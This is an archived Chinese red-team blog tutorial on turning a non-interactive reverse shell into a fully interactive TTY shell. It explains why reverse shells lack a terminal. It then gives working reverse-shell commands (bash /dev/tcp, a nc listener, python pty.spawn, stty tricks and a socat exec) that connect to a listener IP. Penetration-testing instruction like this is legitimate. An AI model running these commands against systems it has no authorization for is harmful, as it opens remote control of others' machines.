---
title: 反弹shell升级为完全交互式shell
author: Sherlock
blog_name: Sherlock
blog_url: https://cina666.github.io/
source_url: https://cina666.github.io/2025/08/15/%E5%8F%8D%E5%BC%B9shell%E5%8D%87%E7%BA%A7%E4%B8%BA%E5%AE%8C%E5%85%A8%E4%BA%A4%E4%BA%92%E5%BC%8Fshell
published_at: '2025-08-15'
archived_at: '2027-01-02'
category: 02-redteam-intranet
tags:
- 智商不够
- 勤勉来凑
- 眼神不太好
summary: 前言当Webshell反弹到服务器上时经常都是非交互式的，具体表现为控制符变成了转义序列。在某些时候就很难下一步操作了，比如需要使用vim时显示一堆的控制符，在Ctrl+C时却退出了Shell 反弹 shell 一般是非交互式的，主要原因和反弹
  shell 的工作方式、网络环境以及终端类型有关。 终端类型问题 反弹 s...
license: 版权归原作者所有
content_hash: sha256:556affad6b84b45ae83ea515ef8593af127409d4512615ecf3ebf9d54bbabf8e
---

> **原文标题**：反弹shell升级为完全交互式shell
> **作者 / 博客**：Sherlock（[Sherlock](https://cina666.github.io/)）
> **原文链接**：<https://cina666.github.io/2025/08/15/%E5%8F%8D%E5%BC%B9shell%E5%8D%87%E7%BA%A7%E4%B8%BA%E5%AE%8C%E5%85%A8%E4%BA%A4%E4%BA%92%E5%BC%8Fshell>
> **发布日期**：2025-08-15 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 前言

当`Webshell`反弹到服务器上时经常都是非交互式的，具体表现为控制符变成了转义序列。在某些时候就很难下一步操作了，比如需要使用`vim`时显示一堆的控制符，在`Ctrl+C`时却退出了Shell

反弹 shell 一般是**非交互式**的，主要原因和反弹 shell 的工作方式、网络环境以及终端类型有关。

---

1. **终端类型问题**

- 反弹 shell 通常是通过 `bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1`、`nc`、`perl` 等方式建立的 TCP 连接。
- 这种 TCP 连接并不是一个 **TTY/PTY（终端设备）**，而只是一个裸的网络数据流。
- 由于没有绑定到伪终端（pseudo-terminal），shell 无法识别终端的特性（例如光标移动、命令补全、`vim`、`top` 这些需要交互控制的程序），所以它表现为**非交互式**。

---

2. **环境变量缺失**

- 正常登录的交互式 shell 会设置一系列环境变量（如 `TERM`、`SHELL`、`PS1` 等），并执行 `/etc/profile`、`~/.bashrc` 这种初始化文件。
- 反弹 shell 启动时通常跳过这些初始化步骤，导致功能受限，看起来“傻傻的”。

---

3. **权限和安全限制**

- 目标机的某些安全配置（如 `nohup`、`restricted shell`）可能会让反弹 shell 运行在**非交互模式**，减少攻击者获取完整控制的可能性。
- 特别是在受限的 CTF 环境、容器、chroot 里，shell 默认就不给你分配 TTY。

---

4. **TCP 连接本质**

- 在你用反弹 shell 时，本质上是一个**程序的标准输入输出**直接绑到 TCP socket 上。
- 这跟你直接 `ssh` 或本地打开终端不同，没有额外的 **终端控制通道**，所以没有命令历史、光标控制等高级交互。

# 升级为完全式shell

## python

> 前提是目标主机上面有python

1、查看监听服务器终端和`STTY`信息

```shell
root@i-wz982ibu6zo1y9jvywxi:~# echo $TERM
xterm
root@i-wz982ibu6zo1y9jvywxi:~# stty -a
speed 38400 baud; rows 33; columns 124; line = 0;
intr = ^C; quit = ^\; erase = ^?; kill = ^U; eof = ^D; eol = <undef>; eol2 = <undef>; swtch = <undef>; start = ^Q;
stop = ^S; susp = ^Z; rprnt = ^R; werase = ^W; lnext = ^V; discard = ^O; min = 1; time = 0;
-parenb -parodd -cmspar cs8 -hupcl -cstopb cread -clocal -crtscts
-ignbrk -brkint -ignpar -parmrk -inpck -istrip -inlcr -igncr icrnl ixon -ixoff -iuclc -ixany -imaxbel -iutf8
opost -olcuc -ocrnl onlcr -onocr -onlret -ofill -ofdel nl0 cr0 tab0 bs0 vt0 ff0
isig icanon iexten echo echoe echok -echonl -noflsh -xcase -tostop -echoprt echoctl echoke -flusho -extproc
```

这里我们的终端信息为`xterm`，stty的行数(rows)为33，列数(columns)为124

2、在监听服务器开启监听

```shell
root@i-wz982ibu6zo1y9jvywxi:~# nc -lvvp 2333
Listening on 0.0.0.0 2333
```

3、在目标机器执行反弹shell命令

```shell
bash -i >& /dev/tcp/47.113.102.46/2333 0>&1
```

4、启用python交互式

```shell
┌──(sherlock㉿LAPTOP-D6OB0LH7)-[~]
└─$ python3 -c 'import pty; pty.spawn("/bin/bash")'
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

5、按下`Ctrl+Z`，后台挂起

6、刷新终端

```shell
root@i-wz982ibu6zo1y9jvywxi:~# stty raw -echo
root@i-wz982ibu6zo1y9jvywxi:~# fg  #这个指令输入的时候不会回显
┌──(sherlock㉿LAPTOP-D6OB0LH7)-[/tmp/frp_0.58.1_linux_amd64]
└─$ reset
```

可能这时候就会有如下的提示询问终端类型，此时就可以直接输入终端信息然后回车

```
reset: unknown terminal type unknown
Terminal type?
```

若无提示需要设置

```shell
┌──(sherlock㉿LAPTOP-D6OB0LH7)-[/tmp/frp_0.58.1_linux_amd64]
└─$ export TERM=xterm
```

根据自己的终端信息设置如下参数

```shell
$ export SHELL=bash
$ stty rows 33 columns 124
```

## socat

> socat的可执行文件可以从[https://github.com/3ndG4me/socat/releases下载](https://github.com/3ndG4me/socat/releases%E4%B8%8B%E8%BD%BD)

1、在监听服务器开启监听

```
$ socat file:`tty`,raw,echo=0 tcp-listen:7777
```

这里的`7777`为监听的端口

2、把socat可执行文件上传到目标机器上

给socat执行文件赋权限：`chmod 777 ./socatx64.bin`

然后执行：

```
user@414e07ee65d84196:~$ ./socatx64.bin exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:47.113.102.46:7777
```

其中`47.113.102.46:7777`为监听服务器的IP和端口

![image-20250815114636734](./images/01.webp)
